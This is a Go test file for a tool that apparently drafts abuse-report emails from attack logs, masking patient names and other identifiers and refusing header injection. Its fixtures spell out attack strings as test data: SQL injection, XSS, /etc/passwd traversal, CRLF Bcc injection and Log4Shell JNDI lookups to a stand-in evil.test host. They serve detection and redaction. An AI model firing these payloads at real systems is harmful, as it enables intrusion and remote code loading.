package abusemail

import (
	"strings"
	"testing"
	"time"

	"github.com/pcmerc/local-athena/internal/attacks"
)

func TestPath(t *testing.T) {
	for in, want := range map[string]string{
		"/":                                       "/",
		"":                                        "/",
		"/.env":                                   "/.env",
		"/.env.production":                        "/.env.production",
		"/.git/config":                            "/.git/config",
		"/wp-login.php":                           "/wp-login.php",
		"/blog/wp-admin/setup-config.php":         "/{masked}/wp-admin/setup-config.php",
		"/cgi-bin/../../../../etc/passwd":         "/cgi-bin/../../../../etc/passwd",
		"/cgi-bin/%2e%2e/%2e%2e/etc/passwd":       "/cgi-bin/../../etc/passwd",
		"/api/v2/login":                           "/api/v2/login",
		"/api/v1/patients/84213":                  "/api/v1/patients/{masked}",
		"/patients/Zelda_Quimby/chart.pdf":        "/patients/{masked}/{masked}",
		"/files/Zelda_Quimby.bak":                 "/files/{masked}",
		"/files/quimby.sql":                       "/files/{masked}",
		"/quimby/.env":                            "/{masked}/.env",
		"/zelda-quimby/wp-login.php":              "/{masked}/wp-login.php",
		"/login?user=zelda.quimby@example.com":    "/login",
		"/login%3Fuser=zelda.quimby@example.com":  "/{masked}",
		"/.env#zelda":                             "/.env",
		"https://shop.example.com/.env?x=1":       "/.env",
		"http://shop.example.com":                 "/",
		"//shop.example.com/admin":                "//{masked}/admin",
		"/a/6f1c2a3e-1111-4222-8333-444455556666": "/a/{masked}",
		"/api/123456789012/users":                 "/api/{masked}/users",
		"/1984/12":                                "/{masked}/12",
		"/\u202eadmin":                            "/{masked}",
		"/admin\r\nBcc: x@example.com":            "/{masked}",
		"/%25%32%35%25%32%35%25%32%35%25%32%35":   "/{masked}",
		"/" + strings.Repeat("a", 5000):           "/{masked}",
		strings.Repeat("/api", 40):                strings.Repeat("/api", 11) + "/…",
	} {
		if got := Path(in); got != want {
			t.Errorf("Path(%.60q) = %q, want %q", in, got, want)
		}
	}
	// A person's name is never one of the words shown, whatever else it means.
	for _, name := range []string{"Grace", "Will", "Mark", "Rose", "Hunter", "Mason", "Brown", "Young"} {
		if got := Path("/" + name); got != "/"+Masked {
			t.Errorf("Path(/%s) = %q", name, got)
		}
	}
}

func TestHost(t *testing.T) {
	for in, want := range map[string]string{
		"shop.example.com": "shop.example.com", "example.com": "example.com", "api.search.example.co.uk": "api.search.example.co.uk",
		"mrn-0312991.shop.example.com": "{masked}.shop.example.com", "zelda.quimby.shop.example.com": "{masked}.shop.example.com",
		"203.0.113.9": "203.0.113.9", "[2001:db8::1]": "[2001:db8::1]", "intranet": "{masked}", "a..example.com": "{masked}", "": "{masked}",
	} {
		if got := Host(in); got != want {
			t.Errorf("Host(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestAttack(t *testing.T) {
	for _, c := range []struct{ url, ua, want, never string }{
		{"/search?q=1%27%20UNION%20SELECT%20password%20FROM%20zelda_quimby--", "", "SQL injection: ", "zelda"},
		{"/patients/zelda.quimby?id=1' or 1=1--", "", "SQL injection: ", "zelda"},
		{"/x?q=<script>alert('zelda quimby')</script>", "", "cross-site scripting: ", "zelda"},
		{"/files/zelda_quimby/../../../../etc/passwd", "", "path traversal: ", "zelda"},
		{"/", "${jndi:ldap://203.0.113.66:1389/a}", "Log4Shell (JNDI): ${jndi:ldap[:]//203.0.113.66:1389/a}", ""},
		{"/", "${jndi:ldap://zelda-quimby.shop.example.com.x7.evil.test/zelda}", "Log4Shell (JNDI): ${jndi:ldap[:]//….evil.test/…}", "zelda"},
		{"/", "${${lower:j}ndi:rmi://evil.test:1099/Zelda_Quimby}", "Log4Shell (JNDI): ${${lower:j}", "zelda"},
	} {
		hits := attacks.Hits(c.url, c.ua)
		if len(hits) == 0 {
			t.Errorf("%s: no attack", c.url)
			continue
		}
		var all []string
		for _, h := range hits {
			all = append(all, Attack(h))
		}
		got := strings.Join(all, "; ")
		if !strings.Contains(got, c.want) || c.never != "" && strings.Contains(strings.ToLower(got), c.never) || strings.Contains(got, "://") {
			t.Errorf("%s %s: %q, want %q in it", c.url, c.ua, got, c.want)
		}
	}
	if got := Attack(attacks.Hit{Kind: "x", Text: "a\r\nBcc: b\u202e" + strings.Repeat("'", 500)}); strings.ContainsAny(got, "\r\n\u202e") || len([]rune(got)) > 90 {
		t.Errorf("not one short line: %q", got)
	}
}

func TestContact(t *testing.T) {
	for in, want := range map[string]string{
		"security@example.com":                      "<security@example.com>",
		" Example Security <security@example.com> ": `"Example Security" <security@example.com>`,
		"security": "", "a@b": "", "": "", "a@example.com, b@example.com": "", "x\r\nBcc: y@example.com <a@example.com>": "",
	} {
		a, err := Contact(in)
		got := ""
		if err == nil {
			got = a.String()
		}
		if got != want {
			t.Errorf("Contact(%q) = %q, %v, want %q", in, got, err, want)
		}
	}
}

func evidence() *Evidence {
	at := time.Date(2026, 12, 10, 10, 0, 0, 0, time.UTC)
	return &Evidence{Client: "203.0.113.7", Requests: 12345, Peak: 240, First: at, Last: at.Add(26 * time.Hour),
		Kinds: []Kind{
			{Key: "attacks", What: "attack attempts: SQL injection", Count: 1204, First: at, Last: at.Add(time.Hour)},
			{Key: "logins", What: "failed logins", Count: 30, First: at, Last: at.Add(26 * time.Hour)},
			{Key: "finding", What: "AWS GuardDuty reported it for scanning ports", Count: 1, First: at, Last: at}},
		Lines: []Line{
			{Time: at, Port: 40123, What: "GET /.env"},
			{Time: at.Add(time.Second), What: "GET /patients/{masked}", Why: "SQL injection: ' or 1=1"}},
		Notes: []string{"for me alone"}}
}

func TestText(t *testing.T) {
	ev := evidence()
	if got, want := ev.Subject(), "Abuse report: web attacks and password guessing from 203.0.113.7, 2026-12-10 to 2026-12-11"; got != want {
		t.Errorf("subject %q", got)
	}
	from, _ := Contact("Example Security <security@example.com>")
	got := ev.Text(Network{Name: "EXAMPLE-NET\r\nBcc: x", CIDR: "203.0.113.0/24"}, from)
	for _, want := range []string{
		"The address 203.0.113.7, in your network EXAMPLE-NET Bcc: x",
		"  First:    2026-12-10 10:00:00 UTC\n  Last:     2026-12-11 12:00:00 UTC\n",
		"  * 1,204 attack attempts: SQL injection (2026-12-10 10:00:00 to 11:00:00)\n",
		"  * AWS GuardDuty reported it for scanning ports (2026-12-10 10:00:00)\n",
		"In all it sent us 12,345 requests, up to 240 in a minute.",
		"  2026-12-10 10:00:00  40123  GET /.env\n  2026-12-10 10:00:01      -  GET /patients/{masked}   (SQL injection: ' or 1=1)\n",
		"{masked} stands for",
		"Regards,\nExample Security\nsecurity@example.com\n",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("no %q in\n%s", want, got)
		}
	}
	bare := *ev
	bare.Lines, bare.Sites = nil, []string{Host("mrn-0312991.shop.example.com")}
	if s := bare.Text(Network{}, nil); !strings.Contains(s, "Target:   {masked}.shop.example.com\n") || !strings.Contains(s, "{masked} stands for") {
		t.Errorf("a masked site:\n%s", s)
	}
	ev.Kinds[1].Count = 1
	if s := ev.Text(Network{}, nil); !strings.Contains(s, "  * 1 failed login (") {
		t.Errorf("one of them:\n%s", s)
	}
	if strings.Contains(got, "for me alone") || strings.Contains(got, "Target") || strings.Contains(got, "\r") {
		t.Errorf("it has a note, a target or a carriage return:\n%s", got)
	}
	if ev.Sites = []string{"shop.example.com"}; !strings.Contains(ev.Text(Network{}, nil), "  Target:   shop.example.com\n") || !strings.Contains(ev.Text(Network{}, nil), Unsigned) {
		t.Error(ev.Text(Network{}, nil))
	}
}
